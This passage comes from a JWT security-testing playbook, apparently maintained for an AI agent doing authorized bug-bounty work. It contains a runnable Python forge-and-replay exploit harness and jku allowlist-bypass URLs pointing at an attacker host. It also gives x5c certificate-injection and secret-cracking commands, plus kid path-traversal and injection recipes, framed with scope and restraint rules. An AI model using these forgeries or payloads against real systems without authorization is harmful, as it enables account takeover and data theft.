- **Empty allowlist / dispatch-after-check.** Some wrappers validate `alg` against a list, then *separately* call a decode that re-reads the header `alg` — the check and the dispatch disagree. The tell: a 200 on a token whose header `alg` the app "rejected." Verify the check actually gates the decode, not just a log line.

---

## Supplement 3 (2026-11-19) — CTF notes: box-staple patterns vs. a live bounty

JWT is a web-CTF staple, and the techniques above are the exact ones challenge authors plant. The mechanics are identical; the *environment* and *goal* differ, and confusing the two wastes time (or burns a program's rules). Where a technique below is a CTF classic, the contrast column says what changes on a real engagement.

| Technique | In a CTF (box staple) | In an authorized bounty |
|---|---|---|
| `alg:none` (2.2) | First thing to try; frequently the intended solve. Author leaves the verifier accepting `none` outright | Rare on maintained stacks but *always* worth one probe — it is free and occasionally present behind a custom wrapper |
| RS→HS confusion (2.3) | Public key is handed to you — served at `/`, `/jwks.json`, `/public.pem`, or printed in a hint | You must *acquire* the key (JWKS, `x5c` in a real token, TLS cert, repo). No key → the test is not demonstrable; say so (2.6) |
| Weak HMAC secret (2.4) | Secret is a rockyou word — `secret`, `password`, `jwt`, `key`, the challenge name | Published framework defaults and leaked repo secrets are the realistic hits; a generic wordlist rarely cracks a production secret. Offline only, always |
| `kid` traversal to `/dev/null` (2.7) | Intended path; sign with empty secret and read the flag as admin | Needs a known-content file and a real `kid`→filesystem flow; blind, higher bar |
| `kid` SQLi (2.7) | Author wires `kid` into a sqlite lookup; `UNION SELECT 'key'` is the solve | Genuine but uncommon; chain carefully and prove with your own account first |
| Embedded `jwk`/`jku` (2.6) | Server fetches your JWKS from a challenge-provided URL, or adopts an embedded key | `jku`/`x5u` fetch is also an SSRF primitive — report the callback even if forgery fails |
| Empty payload `{}` / empty key | Classic "fail-open" solve (see the KathanP19 supplement, and ruby-jwt CVE-2026-45363) | Field-reported but situational; one request, belongs in the post-crack loop |

**What is genuinely different, not just harder:**

- **Goal.** CTF: read the flag / reach `role:admin` / `is_admin:true` on *one* box — forge freely, no rules of engagement, impact is "I got the flag." Bounty: prove acceptance with a token for an account *you control*, escalate to a second account you own only as far as the program allows, and stop. Never forge into a stranger's identity to "prove" it.
- **Reconnaissance.** CTF hands you the key, the source, or an obvious hint. Bounty makes key acquisition (2.6) and library fingerprinting (2.10) the actual work — most of the engagement is deciding whether a row is even demonstrable.
- **Tooling hygiene.** In a CTF, pasting a token into jwt.io is fine — it is your token, on a throwaway box. In a bounty, a target-issued token is a live bearer credential; **never** paste it into jwt.io or any hosted debugger (Appendix B). Decode locally.
- **Typical stacks.** CTF authors reach for Flask + PyJWT, Express + `jsonwebtoken`, or PHP + firebase/php-jwt — so the §2.11–2.15 defaults are exactly the planted bugs. Recognizing the stack often *is* the solve.

**A representative CTF chain** (and why it is a chain, not one bug): decode → see `alg:RS256`, `kid:"keys/live.pem"` → fetch `/keys/live.pem` from the web root (it is served) → RS→HS confuse with that PEM as the HMAC secret → flip `role` to `admin` → 200, flag. Four steps, each a matrix row; the box is "solved" the instant any one of them is the author's intended gap. On a bounty the same chain stalls at step 2 (the key is not served) unless you find it through 2.6 — which is the whole difference.

---

## Supplement 4 (2026-11-19) — post-exploitation evidence capture and reporting craft

A forged-token finding is only as good as the proof that the *server accepted a token you wrote*. Capture, in one tight package:

1. **The forged token, verbatim** — the full `header.payload.signature` string, plus a decode of each segment so the triager sees the tampered claim without re-running your tools. For `alg:none` show the trailing-dot shape; for confusion show which key bytes became the HMAC secret.
2. **The baseline pair.** The intact token's response and the one-byte-flipped token's response (Phase 1.4) — this proves verification normally runs, so acceptance of your forgery is a real bypass, not an unauthenticated endpoint.
3. **The acceptance pair.** The forged request and its 200, beside the same request with the forgery broken returning 401. Two requests, one diff.
4. **Minimal identity proof.** First a forged token for *your own* account (proves acceptance), then a `sub`/`role` swap to a second account *you control* (proves impersonation). Stop there. Do not forge into an uninvolved user to demonstrate reach — describe the reach instead.

**Distinguish the root cause in the title**, because remediation differs: "signature not verified" (matrix rows 1–2), "algorithm not pinned / `none` accepted" (row 3), "RS→HS confusion — public key used as HMAC secret" (row 4, name the library CVE from §2.11–2.15 if version-matched), "`kid` injection" (row 10), "header-supplied key trusted" (row 9). A triager who sees the exact class and the CVE closes faster and pays truer.

```bash
# One-shot evidence bundle for a confusion finding — saves the artifacts a report needs
jwt_tool.py "$FORGED" -R > forged.decoded.txt          # decoded header/payload/claims + lifetime
printf '%s\n' "$FORGED" > forged.token.txt             # the exact string, for copy-paste PoC
curl -s -D baseline.headers -o baseline.body \
  https://api.example.com/api/me -H "Authorization: Bearer $REAL"      # intact
curl -s -D forged.headers   -o forged.body \
  https://api.example.com/api/me -H "Authorization: Bearer $FORGED"    # forged — expect 200
diff <(head -1 baseline.headers) <(head -1 forged.headers)            # status-line delta = the proof
```

**Cleanup and restraint.** Delete any test accounts you registered (especially cross-service accounts from a 2.9 relay). Never exfiltrate more than the single record your PoC needs; a forged-admin token can read everything, which is exactly why you read *one* object and describe the rest. If a `jku`/`x5u` probe hit your callback host, include the request log line (timestamp, source IP, requested path) — it is the cleanest possible evidence of a verifier fetching attacker-controlled key material.

---

## Supplement 5 (2026-11-19) — key-source steering and secret-recovery craft

*Extends Phase 2.4 (cracking) and 2.6 (header-supplied keys) with the bypass and workflow detail those rows compress into a line. A verifier that "validates" the `jku` host, or a secret that "looks random," both fall more often than the one-liners suggest.*

### 5.1 Defeating a `jku`/`x5u` host allowlist

The common defense against the Phase 2.6 fetch attack is a host allowlist: the verifier fetches the JWKS only if the `jku` host matches an expected domain (e.g. `auth.example.com`). That check is URL-parsing, and URL parsing is where it loses. Try these in order against any allowlist-gated fetcher — the goal is a `jku` the allowlist reads as trusted but the HTTP client resolves to your host:

```
# Embedded credentials — parser reads host as auth.example.com, client connects to attacker
https://auth.example.com@attacker.example/jwks.json
https://attacker.example/jwks.json#@auth.example.com     # fragment confusion (reverse)

# Open redirect on the trusted host — allowlist passes, redirect lands on you
https://auth.example.com/redirect?url=https://attacker.example/jwks.json

# Host-component confusion the allowlist substring-matches
https://auth.example.com.attacker.example/jwks.json       # suffix
https://attacker.example/auth.example.com/jwks.json       # path, if the check is "contains"

# Parser desync: different components for allowlist vs. fetch
https://attacker.example\.auth.example.com/jwks.json      # backslash read as '/' by some clients
https://auth.example.com%2f.attacker.example/jwks.json    # encoded-slash host split
```

The highest-yield of these is the **open redirect on the trusted host** chained into `jku`: it needs no parser bug, only a redirect the allowlist already trusts, and the fetcher following a 302 to your JWKS is the whole exploit. If the verifier allowlists but does *not* follow redirects, you still have the SSRF callback (the fetch itself) as a Medium. PortSwigger's JWK/JKU labs are the canonical practice ground; the difference in a bounty is that you must *find* the redirect and confirm the fetcher follows it, not assume it.

### 5.2 `x5c` certificate-chain injection

`x5c` carries an X.509 cert chain (base64 DER, not base64url) in the header. A verifier that trusts the leaf cert's public key *without* validating the chain to a pinned CA will accept a self-signed cert you generate — forge by signing with the matching private key:

```bash
openssl req -x509 -newkey rsa:2048 -keyout x5c.key -out x5c.crt -days 2 -nodes \
  -subj "/CN=auth.example.com"                      # self-signed, CN mimics the real issuer
# DER-encode the cert, base64 (standard, no url-safe), strip headers -> the x5c[0] entry
openssl x509 -in x5c.crt -outform DER | base64 -w0
```

Build a header `{"alg":"RS256","x5c":["<that base64>"]}`, sign the token with `x5c.key`. Acceptance means the verifier adopted your embedded cert's key — identical impact to embedded `jwk` (2.6), different header. The chain-validation variant: some verifiers check that `x5c[0]` chains to `x5c[-1]` but never that `x5c[-1]` is a *trusted* root, so a fully self-consistent attacker chain passes. jwt_tool and Burp's JWT Editor both build the `x5c` form; verify your base64 is standard (`+/`), not base64url, or the DER decode fails silently and you misread the 401 as "secure."

### 5.3 Secret-recovery workflow beyond one wordlist

Phase 2.4 is the single `hashcat -m 16500` line; the real crack is a pipeline. Order by cost:

1. **Zero-cost candidates first.** Default/example secrets from the framework's docs and quickstarts (`your-256-bit-secret`, `supersecret`, `changeme`, `secret`, the literal from the JWT library's README), the project's own repo (`.env.example`, `config.*`, CI YAML, container `ENV`), and leaked configs. A target on a published default is an instant Critical — try these by hand before any GPU.
2. **JWT-tuned wordlists.** `jwt.secrets.list` (ships with jwt_tool), and the SecLists JWT entries beat rockyou for this class — they carry the ecosystem's actual defaults.
3. **Rules amplify.** `hashcat -m 16500 jwt.txt wordlist -r best64.rule` (newer hashcat ships the ruleset as `best66.rule`); for longer guesses, `-a 3` mask attacks on a known prefix.
4. **Alternative crackers** when hashcat is unavailable: `john --format=HMAC-SHA256` on the token, or `c-jwt-cracker` for a pure brute force of short secrets. All three are **offline, on a dumped token** — never against the live endpoint.

Crackability triage: HS256 with a short or dictionary-derived secret is realistically crackable; a 256-bit random secret is not, and burning days of GPU on it is wasted effort — note "secret not recovered within budget" and move on. A recovered secret is not just this token: re-sign *any* claim set with `jwt_tool -T -S hs256 -p "<secret>"`, and it explains every future token the service issues.

### 5.4 Claim-timing and leeway abuse (extends 2.5)

Beyond "is `exp` enforced," the timing checks have their own gaps:

- **Leeway windows.** Many libraries accept a configurable clock-skew leeway (PyJWT `leeway=`, others default 0–60s). A large leeway (minutes) silently extends every token's life past its `exp` — probe by replaying a token a little after expiry and binary-searching the acceptance boundary. A multi-minute leeway on short-lived tokens is a reportable weakening.
- **`iat` in the future / unchecked.** `iat` (issued-at) is often not validated at all; where it is, a future `iat` can sidestep "token too old" logic. `nbf` (not-before) in the future is the mirror — a token that should not yet be valid being accepted is the same class as expiry-not-enforced.
- **`exp` present but ignored on one path.** The claim is enforced on the main verify path but skipped on a refresh, websocket upgrade, or cached-introspection path. Test the *same* expired token across every channel from Phase 1.1 — enforcement is per-code-path, not per-token.
- **Absolute vs. idle lifetime.** A token with a short `exp` that is transparently re-minted forever (sliding session with no absolute cap) is a long-lived credential wearing a short-lived costume; note it alongside refresh-rotation findings.

---

## Supplement 6 (2026-11-19) — a single-request forge-and-replay harness

*Extends the Phase 2 matrix with a runnable, dependency-free executor. For an agent working a token: it forges the keyless/public-material variants and replays each **once**, printing a verdict per row. Pure stdlib — no PyJWT, no network library beyond `urllib` — so it runs anywhere and never touches a wordlist or the live endpoint more than one request per variant. Keyless rows only (none, zero-sig, empty-payload) plus the RS→HS confusion when you supply the public key; cracking and `kid`/`jku` steering stay in their own phases because they need offline work or an attacker host.*

```python
#!/usr/bin/env python3
# Usage: python3 -I jwt_forge_probe.py <URL> <TOKEN> [pubkey.pem]
# Replays the intact token for a 200 baseline, then one forged variant per row.
import sys, json, base64, hmac, hashlib, urllib.request, urllib.error

url, token = sys.argv[1], sys.argv[2]
pub = open(sys.argv[3], "rb").read() if len(sys.argv) > 3 else None

def b64u(b):  # base64url, no padding
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def seg(d):   # dict -> compact base64url JSON segment
    return b64u(json.dumps(d, separators=(",", ":")).encode())

def unb64u(s):  # decode base64url with correct padding
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

h, p, _ = token.split(".")
hdr = json.loads(unb64u(h))
pay = json.loads(unb64u(p))
pay_evil = {**pay, **{k: "admin" for k in ("role", "scope") if k in pay}}  # escalate claims you already see

def forge_none():
    return seg({**hdr, "alg": "none"}) + "." + seg(pay_evil) + "."
def forge_hs_confusion():
    if not pub: return None
    body = (seg({**hdr, "alg": "HS256"}) + "." + seg(pay_evil)).encode()
    sig = hmac.new(pub, body, hashlib.sha256).digest()  # public key bytes AS the HMAC secret
    return body.decode() + "." + b64u(sig)
def forge_es_zero():
    return seg({**hdr, "alg": "ES256"}) + "." + seg(pay_evil) + "." + ("A" * 86)  # 64 zero bytes
def forge_empty_payload():
    return seg({**hdr, "alg": "none"}) + "." + seg({}) + "."

def replay(tok):  # ONE request; returns status
    req = urllib.request.Request(url, headers={"Authorization": "Bearer " + tok})
    try:
        return urllib.request.urlopen(req, timeout=10).status
    except urllib.error.HTTPError as e:
        return e.code

base = replay(token)
print(f"baseline (intact token): {base}")
for name, fn in [("alg:none", forge_none), ("RS->HS confusion", forge_hs_confusion),
                 ("ES256 zero-sig", forge_es_zero), ("empty payload {}", forge_empty_payload)]:
    t = fn()
    if t is None:
        print(f"{name:20} SKIP (no pubkey supplied)"); continue
    code = replay(t)
    verdict = "*** ACCEPTED — FINDING ***" if code == base == 200 else "rejected"
    print(f"{name:20} {code}   {verdict}")
```

```
# Expected on a secure verifier — every forged row bounces:
baseline (intact token): 200
alg:none             401   rejected
RS->HS confusion     401   rejected
ES256 zero-sig       401   rejected
empty payload {}     401   rejected
# Any row printing 200 / ACCEPTED is a Critical: capture that exact token per Supplement 4 and stop.
```

Run it with `-I` (isolated mode) per the environment's untrusted-input discipline, and point it only at an endpoint your Phase 1.2 scoping proved the token actually gates. It forges claims (`role`/`scope` → `admin`) only for an account you already hold; do not aim the escalation at another identity to "confirm" it — that is the line Supplement 3 draws between a CTF and a program. The harness is a fast triage, not a replacement for jwt_tool's depth: once a row flags, switch to `jwt_tool`/Burp JWT Editor to build the reportable PoC and to run the rows this script deliberately omits.

---

## References (Supplement 2–6, added 2026-11-19)

- NVD, CVE-2022-29217 (PyJWT key confusion, non-blocklisted public key formats; fix 2.4.0) — https://nvd.nist.gov/vuln/detail/CVE-2022-29217
- GHSA-ffqj-6fqr-9h24, PyJWT key confusion — https://github.com/jpadilla/pyjwt/security/advisories/GHSA-ffqj-6fqr-9h24
- CVE-2024-53861 (PyJWT issuer partial/substring match; fix 2.10.1) — https://bugzilla.redhat.com/show_bug.cgi?id=2329527
- GHSA-ffc3-869f-jxw9 / CVE-2026-102268 (PyJWT mutated-PEM confusion; fix 2.14.0) — https://github.com/advisories/GHSA-ffc3-869f-jxw9
- NVD, CVE-2024-33663 (python-jose algorithm confusion, ECDSA/DER) — https://nvd.nist.gov/vuln/detail/cve-2024-33663
- GHSA-cjwg-qfpm-7377, python-jose JWE decode DoS (CVE-2024-33664) — https://github.com/advisories/GHSA-cjwg-qfpm-7377
- OSV / Red Hat, CVE-2026-85394 (python-jose DER public key as HMAC secret; no fixed release) — https://access.redhat.com/security/cve/cve-2026-85394
- NVD, CVE-2022-23540 (node jsonwebtoken `none` fallback; fix 9.0.0) — https://nvd.nist.gov/vuln/detail/cve-2022-23540
- NVD, CVE-2022-23541 (node jsonwebtoken key-retrieval type confusion) — https://nvd.nist.gov/vuln/detail/CVE-2022-23541
- cybersecurity-help, node-jsonwebtoken multi-CVE advisory (23529/23540/23541, fix 9.0.0) — https://www.cybersecurity-help.cz/vdb/SB2023011632
- NVD, CVE-2020-26160 (golang jwt-go `aud` array verification bypass) — https://nvd.nist.gov/vuln/detail/cve-2020-26160
- GO-2025-3553 / CVE-2025-30204 (golang-jwt header-parse memory DoS; fix 4.5.2 / 5.2.2) — https://pkg.go.dev/vuln/GO-2025-3553
- NVD, CVE-2021-46743 (firebase/php-jwt `kid` key/algorithm type confusion; fix 6.0.0) — https://nvd.nist.gov/vuln/detail/CVE-2021-46743
- GHSA-h533-5v22-8vcp (firebase/php-jwt `none` treated as valid) — https://osv.dev/vulnerability/GHSA-h533-5v22-8vcp
- CVE-2026-45363 (ruby-jwt empty-key HMAC accepted; fix 2.10.3 / 3.2.0) — https://access.redhat.com/security/cve/CVE-2026-45363
- CVE-2022-21449 (ECDSA "psychic signature" all-zero, JDK; the ES256 zero-sig class) — https://neilmadden.blog/2022/04/19/psychic-signatures-in-java/
- PortSwigger Web Security Academy, JWT attacks (jwk/jku/kid injection labs, jku host-allowlist bypass) — https://portswigger.net/web-security/jwt
- PortSwigger, JWK/JKU header injection labs — https://portswigger.net/web-security/jwt/algorithm-confusion
- Intigriti, exploiting JWT vulnerabilities (kid traversal / SQLi field notes) — https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-jwt-vulnerabilities
- ticarpi jwt_tool wiki, attack methodology and exploit modes (`-X a/k/s`, `-C`, `-T`) — https://github.com/ticarpi/jwt_tool/wiki/Attack-Methodology
- SecLists, JWT secret wordlists — https://github.com/danielmiessler/SecLists
- hashcat mode 16500 (JWT, HMAC-SHA) reference — https://hashcat.net/wiki/doku.php?id=example_hashes
- CVE-2015-9235 (node-jsonwebtoken original RS256→HS256 confusion) — https://nvd.nist.gov/vuln/detail/CVE-2015-9235
- CVE-2026-32597 (PyJWT unknown `crit` header extensions accepted; fix 2.12.0; PyJWT Sept-2026 advisory cluster) — https://nvd.nist.gov/vuln/detail/CVE-2026-32597
- CVE-2026-101918 (PyJWT nested-JSON RecursionError DoS; fix 2.15.0; PyJWT Sept-2026 advisory cluster) — https://nvd.nist.gov/vuln/detail/CVE-2026-101918
- CVE-2026-102271 (PyJWT DER-key confusion variant; fix 2.15.0) — https://nvd.nist.gov/vuln/detail/CVE-2026-102271

*Supplement added 2026-11-19 by claude-opus-4-8: library-specific verification footguns (python-jose, PyJWT, node jsonwebtoken, golang-jwt, firebase/php-jwt, ruby-jwt) with CVE numbers and version floors (Supplement 2); algorithm-allowlist bypass craft (2.16); a CTF-vs-bounty contrast block (Supplement 3); post-exploitation evidence capture (Supplement 4); jku/x5u host-allowlist bypass, x5c chain injection, secret-recovery workflow, and claim-timing/leeway abuse (Supplement 5); and a dependency-free forge-and-replay harness (Supplement 6). Sources: NVD and GitHub Security Advisories (GHSA) for every CVE, Red Hat / OSV / Go vuln DB where NVD was thin, PortSwigger Web Security Academy, Intigriti, and the jwt_tool wiki for field/CTF technique; each CVE re-verified against its primary advisory at write time. Extends Phases 2–4; no existing content altered beyond the frontmatter version/provenance bump.*

## Supplement 7 (2026-12-03) — key-source probing, Burp mechanics, and claim pivots

### 7.1 Key-source probe list (extends 2.3)

When no JWKS URL is advertised, brute the common key paths before concluding the verifier's key is unavailable — the public key is often sitting on a predictable path:

```
/.well-known/jwks.json             /api/.well-known/jwks.json           /auth/.well-known/jwks.json
/.well-known/keys                  /api/keys                            /auth/keys
/.well-known/openid-configuration  /api/v1/keys                         /certs
/jwks                              /oauth2/jwks                         /common/discovery/keys
/jwks.json                         /oauth2/keys                         /openid-configuration
/jwks_endpoint                     /oauth2/v1/keys                      /openid/connect/jwks.json
/jwt.pem                           /public.pem                          /public_keys
/jwt.pub                           /publickey                           /rsa/public.key
/keys                              /public-keys                         /public-cert.pem
/v1/keys
```

Burp Intruder URL-encodes payload characters by default — disable that for path probes or the requests will not hit the paths you listed. Three key sources exist beyond these paths: `jku`/`x5u` URLs already inside captured tokens, the live TLS certificate (2.3's `openssl s_client` peel — tokens are sometimes signed with the web server's TLS private key), and the token's own `x5c` (Supplement 5.2).

### 7.2 JWT Editor mechanical for the kid → empty-file trick (extends 2.7)

2.7 signs the empty secret with jwt_tool (`-p ""`). The Burp-only equivalent:

1. JWT Editor extension tab → New Symmetric Key → Generate, then replace the `k` value with `AA==` (base64-encoded null byte — the empty-secret stand-in this lab-tested recipe uses).
2. Repeater's JSON Web Token tab → set `kid` to `../../../../../../../dev/null`.
3. Sign → select the HS256 key → "Don't modify header" → send.

The rest of 2.7's ladder is unchanged: any known-content file works (`/proc/sys/kernel/randomize_va_space` = `2\n`), and an upload primitive that can place a key file on disk turns `kid` into an asymmetric forgery — point it at your own public key and its known path.

### 7.3 Key-bytes hygiene in confusion attacks (extends 2.3)

The forgery HMAC is keyed on the exact bytes the verifier holds; near-misses waste the attempt:

- A trailing newline in a pasted PEM changes the key bytes — strip it (JWT Editor's key-confusion attack has a strip-newlines option; this bullet is the mechanical reason it exists).
- When creating a key from a discovery document, paste the JWK object, not the enclosing JWKS container.
- Try each representation — JWK, PEM, raw DER — before concluding the verifier pins algorithms: each representation is a different HMAC key, which is the mechanical cause behind 2.3's "if one form fails, try the other".

### 7.4 Claims as cross-attack pivots (extends 1.3)

Add to the token card even when verification proves solid: payload claims are content, not just auth material. `password`, `totpSecret` (Juice Shop ships both), internal user IDs, and tokens for sibling services (2.9 relay fuel) feed findings unrelated to JWT auth — credential reuse, OTP bypass, account-takeover chains. A hardened verifier does not neutralize a leaky payload; the payload is still a disclosure surface.

### References (Supplement 7, added 2026-12-03)

- TrustedSec — "Keys to JWT Assessments: From a Cheat Sheet to a Deep Dive" (Aaron James, 2026-02-05; accessed 2026-12-03) — https://trustedsec.com/blog/keys-to-jwt-assessments-from-a-cheat-sheet-to-a-deep-dive
- ticarpi jwt_tool wiki — "Finding Public Keys" (canonical form of the 7.1 path list) — https://github.com/ticarpi/jwt_tool/wiki/Finding-Public-Keys
- aaroncjames/jwt_lab — flag-driven vulnerable JWT app, practice target for every attack above — https://github.com/aaroncjames/jwt_lab

*Supplement added 2026-12-03: key-source probe list, JWT-Editor mechanics for the kid empty-file trick, confusion-attack key-bytes hygiene, and claims-as-pivots — rewritten (not imported) from the TrustedSec JWT assessment article; source and access date in References. Extends 1.3, 2.3, and 2.7; no existing content altered beyond the frontmatter version/source/provenance/last-refresh bump.*

---

## Supplement 8 (2026-12-15) — missing-segment tokens, kid's remaining rungs, and OSINT secret hunting

*Source: Intigriti, "Exploiting JWT vulnerabilities: A complete guide" (Ayoub; published 2025-11-07, last updated 2026-10-15; accessed 2026-12-15) — already carried in References for its kid field notes; this pass re-read the article end-to-end and folds in the five operator deltas the earlier ingest left unmapped. Diff-first against the whole file; additions only, no new CVEs to verify (the article's sole CVE, 2018-0114, was already checked against NVD).*

### 8.1 The two-segment token — signature absent, not empty (extends 2.2)

2.2 sends `alg:none` with a trailing dot and an empty third segment. The sibling parser bug keeps the token *shorter*: `header.payload` and stop — no trailing dot, no third segment, `alg` left as issued. Verifiers written as "if a signature is present, verify it" — a shape developers reach for to support unsigned sharing links or config presets — have nothing present to verify and fall open. Cross the two axes: two-segment with the original `alg`, two-segment with `alg:none`, and 2.2's three-segment empty-signature form. Each lands on a different branch of the parser and costs one request. The secure response is the library's structural-fail wording from 2.10 (`Not enough segments`, `Wrong number of segments`).

### 8.2 kid's remaining rungs: URL fetch and NoSQL (extends 2.7)

2.7's ladder climbs file path → SQL → shell. Two rungs it skipped:

- **`kid` → URL fetch (SSRF).** Where the key service resolves keys over HTTP (a `kid` of `keys/2026-01` fetched as `https://keys.internal.example/<kid>`), the header value steers the request. Point it at a callback host for a blind proof — the same fetch logic 2.6 reaches through `jku`/`x5u`, arrived at through a field the target never treated as a URL.
- **`kid` → NoSQL lookup.** Where keys live in MongoDB, `kid` is a query operand, not a string concatenation — the injection shapes are operator injection (`{"$ne": ""}`, `$regex`) rather than quote-breakout, and the win condition is unchanged: force a known secret as the returned key and sign with it (2.7 step 3's goal, different grammar).

### 8.3 OSINT for hardcoded secrets (extends 2.4 and 5.3)

5.3 hunts defaults inside the project's own repo. The broader sweep for a secret that was never meant to be public — run it before burning any GPU time:

- **GitHub code search** — `"jwt" "<target-domain>"`, `"HS256" "<org>"`, filename-scoped hits on `.env`, `application.yml`, `docker-compose.yml` against the target's org and product names. Gists, abandoned forks, and branches that never merged all count: secrets leak in pushed code that never reached main.
- **Google dorking** — `site:github.com <target> jwt`, `site:pastebin.com "<target>" "SECRET_KEY"`, and the target's own bundles: `site:example.com filetype:js`, then grep the pulled JS for `secret`/`jwt`/`sign` next to base64-looking values.
- **Verify before reporting.** A secret in client-side JavaScript first means the token is minted client-side (1.4 provenance); confirm the server actually verifies with that same material before claiming forgery — an unused or decoy value sitting in a bundle is not a bypass.

### 8.4 Non-session JWTs are in scope (extends the In-scope statement and 1.1)

Bearer/OAuth/service tokens are the bread, but JWTs also gate operations where the session framing misleads — and these classes are frequently the least-hardened token code in an app:

- **Password-reset and email-confirmation tokens** — a reset JWT under a cracked weak secret or an accepted `alg:none` is account takeover on any address you can enumerate; the only property that makes a reset token safe is a short, enforced `exp`, so the 2.5 checks apply here with more force. Trigger the flow on your own account first — the reset token never appears in proxy history until you do, so 1.1's regex cannot find it unaided.
- **Sharing and invitation links** — token travels in the URL, usually verified by a separate, simpler code path than the auth middleware; test it against the full Phase 2 matrix independently.
- **Object-access tokens** (document links, feature presets, in-app configuration) — the unsigned-by-design candidates; the parser that accepts them is sometimes the very same code that verifies session tokens.

### 8.5 Payload hygiene alone is an informative (extends Phase 4)

Sensitive claims (billing data, emails, other PII) sitting in an unencrypted payload is a best-practice violation, not a vulnerability — programs routinely reject such submissions as informative unless they feed a chain. Report the leak only as the first link of a concrete second finding (7.4's pivots: `password`, `totpSecret`, internal user IDs), or leave it out of the report entirely.

### References (Supplement 8, added 2026-12-15)

- Intigriti — "Exploiting JWT vulnerabilities: A complete guide" (Ayoub; published 2025-11-07, last updated 2026-10-15; accessed 2026-12-15) — https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-jwt-vulnerabilities

*Supplement added 2026-12-15: the two-segment missing-signature variant (8.1), `kid` URL-fetch SSRF and NoSQL rungs (8.2), OSINT hardcoded-secret hunting (8.3), non-session token scope — reset/confirmation/invitation/object tokens (8.4), and the payload-hygiene-is-informative reporting note (8.5) — rewritten, not imported, from the Intigriti JWT guide; the source was already in References, and this pass closed the deltas the earlier ingest left unmapped. Extends 2.2, 2.4/5.3, 2.7, the In-scope statement and 1.1, and Phase 4; no existing content altered beyond the frontmatter version/source/provenance/last-refresh bump.*

---

## Supplement 9 (2026-12-15) — key recovery from the signatures, and the revocation lifecycle

*Source: Vaadata, "JWT (JSON Web Token): Vulnerabilities, Common Attacks and Security Best Practices" (Lorenzo Carte & Amin Traoré; accessed 2026-12-15). Diff-first: signature-not-verified, `alg:none` with case variants, weak-secret cracking, `jwk`/`jku`/`kid` injection, algorithm confusion including the JWK↔PEM representation dance (7.3), the jku-SSRF note, and the best-practice list are all covered above (2.1–2.7, 2.16, Phase 3). Two operator deltas and two one-line mechanics survive.*

### 9.1 Recovering the public key from the signatures themselves (extends 2.3 and 7.1)

2.3's confusion attack needs the public key, and 7.1's acquisition order ends with "conclude the verifier's key is unavailable" when the probe paths 404 and no `jku`/`x5u`/TLS-cert source exists. There is one more source: **the tokens you already hold.** An RS256 signature satisfies `s^e ≡ m (mod n)` where `m` is the deterministic PKCS#1 v1.5-padded header+payload and `e` is the small public exponent (65537) — so `s^e − m` is a multiple of `n`. Take two RS256 tokens signed over *different* payloads (two accounts, or two requests), compute both `s^e − m` values, and their GCD is `n` up to a small cofactor. No server cooperation, no exposed endpoint.

`rsa_sign2n` (silentsignal) implements the whole pipeline: feed it two JWTs and it emits the candidate modulus plus ready-made HS256 tokens signed with the recovered key in X.509 PEM form — replay each candidate directly (the tool handles the JWK↔PEM conversion 7.3 warns about). `jwt-key-recovery` (FlorianPicca; blackarch-cracker) is the same recovery standalone. Note what this is not: recovering `n` is not a private-key compromise — it only arms the HS256 confusion, which is exactly what 2.3 needs. Practical consequence: any RS256 target that ever issues two tokens has a reachable public key; a missing JWKS endpoint never closes the 2.3 row, only the report's key-acquisition narrative changes.

### 9.2 The revocation lifecycle — logout, password rotation, deactivation (extends 2.5 and 5.4)

A stateless token cannot be revoked before its `exp` unless the verifier adds server-side state (a `jti` denylist) — most deployments skip that, and the gap is a finding no signature probe will surface. Three replays with the token you already hold:

- **Logout.** Log out in the UI, then replay the pre-logout token. Clients usually just delete the token from storage; whether the server half of the session dies is the question. Acceptance means "logout" is cosmetic.
- **Password change / reset.** Rotate the password, then replay the pre-rotation token. This is the ATO-persistence class: a token stolen before rotation remains valid after — a stolen session outliving the credential fix that was supposed to kill it. Severity scales with what the token still reaches (5.4's absolute-vs-sliding lifetime framing applies).
- **Account deactivation / deletion.** Disable the account (or remove a tenant member), replay. A live token on a dead account is the 2.9 relay finding's uglier sibling.

Report as session-management: "token survives credential rotation and account state changes," replay pair as evidence, the business expectation named. Remediation is the denylist the stateless design chose to avoid — say so; a short `exp` (2.5) is the half-measure, not the fix.

### 9.3 `kid` must match in the jku attack (extends 2.6)

The verifier picks a key out of your hosted JWKS *by `kid`* — the `kid` in the token header must equal the `kid` inside your hosted JWK, or the lookup fails with a key-not-found error that reads as "secure" while the attack is merely misconfigured. Match them before re-running the row.

### 9.4 The concrete SecLists wordlist (extends 2.4 and 5.3)

5.3's "SecLists JWT entries" is `Passwords/scraped-JWT-secrets.txt` — the ecosystem's leaked and default JWT secrets scraped into one list; it precedes rockyou in the crack order.

### References (Supplement 9, added 2026-12-15)

- Vaadata — "JWT (JSON Web Token): Vulnerabilities, Common Attacks and Security Best Practices" (Lorenzo Carte & Amin Traoré; accessed 2026-12-15) — https://www.vaadata.com/en/blog/jwt-json-web-token-vulnerabilities-common-attacks-and-security-best-practices/
- silentsignal/rsa_sign2n — RSA public-key recovery from JWT signature pairs — https://github.com/silentsignal/rsa_sign2n
- FlorianPicca/JWT-Key-Recovery — standalone public-key recovery from JWTs — https://github.com/FlorianPicca/JWT-Key-Recovery
- SecLists, scraped-JWT-secrets wordlist — https://github.com/danielmiessler/SecLists/blob/master/Passwords/scraped-JWT-secrets.txt

*Supplement added 2026-12-15: RSA public-key recovery from two signatures (rsa_sign2n / jwt-key-recovery) as the last rung of the 2.3/7.1 key-acquisition order (9.1); revocation-lifecycle probes — logout, password rotation, account deactivation (9.2); the jku `kid`-match mechanic (9.3); and the concrete SecLists JWT wordlist name (9.4) — rewritten, not imported, from the Vaadata JWT guide. Extends 2.3/7.1, 2.5/5.4, 2.6, and 2.4/5.3; no existing content altered beyond the frontmatter version/source/provenance bump.*

---

## Supplement 10 (2026-12-15) — confusion guard bypasses, JWE attacks, and the JWKS cache surface

*Source: research digest verified against primary advisories (NVD, GHSA, vendor release notes) during authoring. Every CVE below was re-checked against its NVD or GitHub Security Advisory record; items the digest left unverified are excluded (see closeout). Extends the Phase 2 matrix, Phase 1 transport checks, and Appendix B tooling. Nothing above was rewritten.*

### 10.1 Algorithm-confusion guard bypasses: the 2026 wave (extends 2.3, 2.12)

